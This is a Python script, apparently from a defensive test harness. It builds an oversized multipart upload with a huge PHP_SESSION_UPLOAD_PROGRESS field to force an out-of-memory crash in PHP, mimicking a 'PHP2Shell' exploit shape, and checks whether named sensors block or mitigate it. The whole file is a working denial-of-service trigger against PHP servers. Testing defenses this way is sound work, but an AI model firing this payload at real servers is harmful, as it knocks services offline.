#!/usr/bin/env python3
"""trigger-OOM.py — PHP2Shell-shape multipart with a huge PHP_SESSION_UPLOAD_PROGRESS
value, so php_session_rfc1867_callback's smart_str_appendl OOMs on first FORMDATA
dispatch (session.c FORMDATA case:
    smart_str_appendl(&progress->key, *data->value, value_len))

Why this is "live" on mod_php 8.5.4:
  - PoC619's control-flow hijack targets lsphp heap layout, doesn't land on mod_php
  - This script uses the SAME multipart shape (so php2shell_sensor matches the
    pattern) but swaps the dormant forged-fcall payload for a visible outcome:
    smart_str_appendl of a 12MB value with memory_limit=16M -> _zend_bailout

Observable outcomes (status code AND body — the status alone is misleading
because both Apache and LiteSpeed serve the fatal-error HTML with HTTP 200
when OOM happens mid-request; see the "CRASHED" detector below):

  baseline (no defense):           HTTP 200 + body contains "Allowed memory size"  -> CRASHED (OOM fired)
  php2shell_sensor --mode block:   HTTP 200 + body is the normal upload-form HTML  -> CLEAN (OOM never ran)
  php_sensor --mitigate-oom:       HTTP 000 (or empty) — connection reset          -> MITIGATED (worker SIGKILLed before flush)
"""
import argparse, socket, time

def part(b, name, body):
    return b"--" + b + b"\r\nContent-Disposition: form-data; name=\"" + \
        name.encode() + b"\"\r\n\r\n" + body

def file_part(b, name, filename, body):
    return b"--" + b + b"\r\nContent-Disposition: form-data; name=\"" + \
        name.encode() + b"\"; filename=\"" + filename.encode() + b"\"\r\n\r\n" + body

def build(sid, big_bytes, n_tparts):
    b = b"CRASHBOUND"
    chunks = []
    chunks.append(part(b, "PHPSESSID", sid.encode()))
    chunks.append(part(b, "PHP_SESSION_UPLOAD_PROGRESS", big_bytes))
    chunks.append(file_part(b, "f", "a", b"filler"))
    spray = b"A" * 280
    for _ in range(n_tparts):
        chunks.append(part(b, "t[]", spray))
    body = b"\r\n".join(chunks) + b"\r\n--" + b + b"--\r\n"
    return b, body

def send(host, port, path, body, boundary):
    head = (
        f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: {len(body)}\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary.decode()}\r\n"
        "User-Agent: php2shell-crash\r\nConnection: close\r\n\r\n"
    ).encode()
    s = socket.create_connection((host, port), timeout=15)
    s.sendall(head + body)
    try:
        resp = s.recv(16384)
    except (ConnectionResetError, socket.timeout):
        resp = b""
    s.close()
    return resp

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="192.0.2.5")
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--path", default="/webapp/upload.php")
    ap.add_argument("--size", type=int, default=12*1024*1024, help="PHP_SESSION_UPLOAD_PROGRESS value bytes")
    # SIDs must be alphanumeric + '-' + ',' only; underscores are rejected by
    # PHP's session_id validation ("Session ID too long or contains illegal chars").
    ap.add_argument("--sid", default=f"crash{int(time.time())}")
    ap.add_argument("--tparts", type=int, default=149)
    a = ap.parse_args()

    big = b"X" * a.size
    boundary, body = build(a.sid, big, a.tparts)
    print(f"[trigger-OOM] sending multipart: PHP_SESSION_UPLOAD_PROGRESS={a.size}B value, {a.tparts} t[] parts, SID={a.sid}")
    print(f"[trigger-OOM] body-size={len(body)}B  target=http://{a.host}:{a.port}{a.path}")
    t0 = time.time()
    resp = send(a.host, a.port, a.path, body, boundary)
    dt = time.time() - t0

    # Empty response = connection reset = php_sensor mitigation on Apache
    if not resp:
        print(f"[trigger-OOM] MITIGATED  no-response (connection reset -- worker SIGKILLed)  time={dt:.2f}s")
        return

    status_line = resp.split(b"\r\n", 1)[0].decode("latin1", "replace")
    resp_body = resp.split(b"\r\n\r\n", 1)[-1] if b"\r\n\r\n" in resp else b""
    body_bytes = len(resp_body)

    # Pull the numeric status from "HTTP/1.1 503 Service Unavailable"
    try:
        status_code = int(status_line.split(" ", 2)[1])
    except (IndexError, ValueError):
        status_code = 0

    # Classification order matters:
    #   1. 5xx status = SAPI noticed the worker died (LiteSpeed: 503 error page;
    #      Apache may also send 500 instead of resetting).  Either way: MITIGATED.
    #   2. Body contains PHP fatal-error markers = the PHP process got FAR
    #      enough to write its error-buffer before the bailout.  OOM fired,
    #      no mitigation.  CRASHED.
    #   3. Body looks like our upload-form HTML = normal execution, OOM
    #      was prevented (either by php2shell_sensor's block or because the
    #      attack didn't actually trigger OOM on this binary).  CLEAN.
    #   4. Otherwise UNKNOWN.
    OOM_MARKERS = (b"Allowed memory size", b"memory_limit",
                   b"exhausted", b"Fatal error")
    FORM_MARKERS = (b'<form method="POST"', b"<title>Upload</title>")
    oom_hit  = any(m in resp_body for m in OOM_MARKERS)
    form_hit = any(m in resp_body for m in FORM_MARKERS)

    if status_code >= 500:
        verdict = (f"MITIGATED (SAPI served {status_code} -- worker SIGKILLed before "
                   "it could flush its own response)")
    elif oom_hit:
        verdict = "CRASHED  (OOM fatal-error in body -- no mitigation)"
    elif form_hit:
        verdict = "CLEAN    (normal form HTML -- php2shell block prevented the OOM)"
    else:
        verdict = "UNKNOWN  (body did not match OOM/form/mitigation fingerprints)"

    print(f"[trigger-OOM] {verdict}")
    print(f"               {status_line}  body={body_bytes}B  time={dt:.2f}s")
    # Show the first 200 B of body so the operator can eyeball the raw signal
    preview = resp_body[:200].decode("latin1", "replace").replace("\r", "").replace("\n", " ")
    print(f"               body[:200]= {preview}")

if __name__ == "__main__":
    main()
